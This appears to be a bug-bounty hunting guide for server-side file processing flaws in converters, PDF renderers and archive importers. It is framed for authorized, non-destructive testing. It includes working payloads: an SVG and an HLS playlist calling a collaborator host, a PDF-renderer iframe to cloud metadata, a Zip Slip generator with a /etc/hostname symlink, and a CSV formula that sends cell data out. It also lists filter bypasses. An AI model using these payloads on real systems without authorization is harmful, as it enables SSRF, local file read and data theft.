---
name: hunt-file-processing
description: Hunting skill for server-side file processing — what converters, thumbnailers and importers do with a benign-looking upload. Covers ImageMagick/GraphicsMagick/Ghostscript polyglots and delegates, ExifTool metadata RCE, FFmpeg HLS/concat playlists for SSRF and local file read, HTML/office-to-PDF renderers (wkhtmltopdf, headless Chrome, LibreOffice) fetching internal URLs, SVG/DOCX/XLSX XXE, diagram and markup renderers with includes, Zip Slip and symlink extraction in import/restore/plugin flows, and CSV formula injection grading. Out-of-band detection first, destructive payloads never. Built from 33 cited HackerOne reports; the top case was $20,000 RCE through metadata stripping.
sources: hackerone_public, kb_corpus, portswigger_research
report_count: 33
---

## Crown Jewel Targets

Any feature that **transforms** an uploaded file on the server:

- Avatars, logos, attachments → thumbnails and metadata stripping (ImageMagick, libvips,
  ExifTool).
- Video uploads → FFmpeg transcoding, GIF conversion, previews.
- Invoices, reports, exports, "print" → HTML or office documents rendered to PDF.
- Document previews → LibreOffice, office thumbnailers.
- Imports, restores, themes, plugins → archive extraction.
- Wikis and issue trackers → diagram and markup renderers.

The paid reports are RCE ($20,000), SSRF into internal services ($4,000) and local file
read — all from files that looked like images, videos or documents.

## Attack Surface Signals

- Output that differs from input: resized images, stripped metadata, transcoded video,
  generated PDFs, previews.
- Response headers or PDF metadata naming the tool (`Producer: wkhtmltopdf`,
  `Skia/PDF`, `LibreOffice`, `Ghostscript`).
- Upload features accepting many formats ("any image", "any document").
- Import/restore features accepting `.zip`, `.tar.gz`, `.tgz`.

## Step-by-Step Hunting Methodology

1. **Identify the processor.** Upload a normal file and inspect the output: EXIF removed?
   Resized? PDF producer string? Error messages with tool names? Look up the version's CVEs
   (`cbh kb cve` / `cve-exposure-triage`).
2. **Use out-of-band detection.** Every payload below should call your own
   DNS/HTTP collaborator instead of reading or executing anything first.
3. **Content vs extension.** Upload files whose extension is allowed but whose magic bytes
   are another format: PostScript/EPS, MVG, SVG, DjVu, HLS playlist in an `.avi`.
4. **Image toolchain.** SVG with external `href` (SSRF); MVG/`url()` delegates; EPS/PS for
   Ghostscript; DjVu for ExifTool on vulnerable versions.
5. **Video.** HLS playlist with an `http://` segment to your collaborator (SSRF); if it
   fetches, try a `file://` segment concatenated into frames for local file read.
6. **PDF renderers.** In every user field that reaches a PDF (names, addresses, notes,
   line items), inject `<img src=collab>`; if fetched, try `<iframe>` to internal
   metadata and `file:///` with JavaScript enabled renderers.
7. **XML formats.** DOCX/XLSX/ODT/SVG/GPX with external entities (`hunt-xxe`).
8. **Renderers.** Diagram, PlantUML, LaTeX, AsciiDoc includes (`!include`, `\input`,
   `include::`).
9. **Archives.** Entries named `../../cbh-test.txt` and symlinks to `/etc/hostname`;
   import, then check whether the file escaped or the symlink content is served back.
10. **Stop at proof.** A collaborator hit, `/etc/hostname`, or `id` via DNS is enough.

## Payload & Detection Patterns

### SVG SSRF
```xml
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://COLLAB.example/svg" width="1" height="1"/>
</svg>
```

### FFmpeg HLS (saved as `video.avi`)
```
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://COLLAB.example/hls
#EXT-X-ENDLIST
```

### PDF renderer
```html
<img src="http://COLLAB.example/pdf">
<iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="400"></iframe>
<script>document.write(location.href)</script>   <!-- reveals file:// or internal origin -->
```

### Zip Slip
```bash
python3 - <<'EOF'
import zipfile, io
z = zipfile.ZipFile("slip.zip", "w")
z.writestr("../../cbh-slip-test.txt", "cbh")
z.close()
EOF
ln -s /etc/hostname link && zip --symlinks sym.zip link
```

### CSV formula injection
```
=HYPERLINK("http://COLLAB.example/?d="&A1,"click")
```
Report CSV injection only where the program accepts it and a realistic victim opens the
export in a current spreadsheet program.

## Common Root Causes

- Decoders selected by magic bytes while validation checks only the extension.
- Native toolchains with delegates enabled (Ghostscript, MVG, URL readers).
- Renderers with network and file access running inside the trusted network.
- Extraction code joining entry names to a destination without normalizing or rejecting
  `..` and symlinks.
- Processing in the web application's own process and privileges.

## Bypass Techniques

- Extension allowlist → polyglots and content-type sniffing.
- `file://` blocked in renderer → `http://localhost`, redirects from your server,
  `<link rel=attachment>` in some renderers.
- SVG sanitized for scripts → `xlink:href`, CSS `@import`, `<use>`.
- Traversal blocked in names → symlink, hard link or absolute paths; Windows `..\`.
- Fixed tool version in one pipeline → another pipeline (avatars vs attachments vs
  imports) using an older build.

## Gate 0 Validation

1. Collaborator interaction log, or the content of a harmless local file, in the output.
2. The tool and version, if identifiable.
3. No destructive commands, no internal data beyond the proof file or metadata endpoint
   listing.
4. Reproduction steps with the exact file attached.

## Real Impact Examples

### Scenario A: metadata stripping to RCE
Uploaded images were passed to ExifTool to strip metadata; a DjVu file with an image
extension triggered code execution in ExifTool's parser
(<https://hackerone.com/reports/1154542>).

### Scenario B: video upload to local file read
A video upload was transcoded with FFmpeg; an HLS playlist disguised as a video made FFmpeg
read a local file into the output frames (<https://hackerone.com/reports/1062888>).

## Related Skills & Chains

- `hunt-file-upload` — storing dangerous files (web shells, stored XSS).
- `hunt-ssrf` — what to reach once a renderer fetches URLs.
- `hunt-xxe` — XML-based formats.
- `hunt-lfi` — traversal beyond archives.
- `hunt-app-dos` — decompression and pixel bombs.
- `cve-exposure-triage` — processor versions with known CVEs.
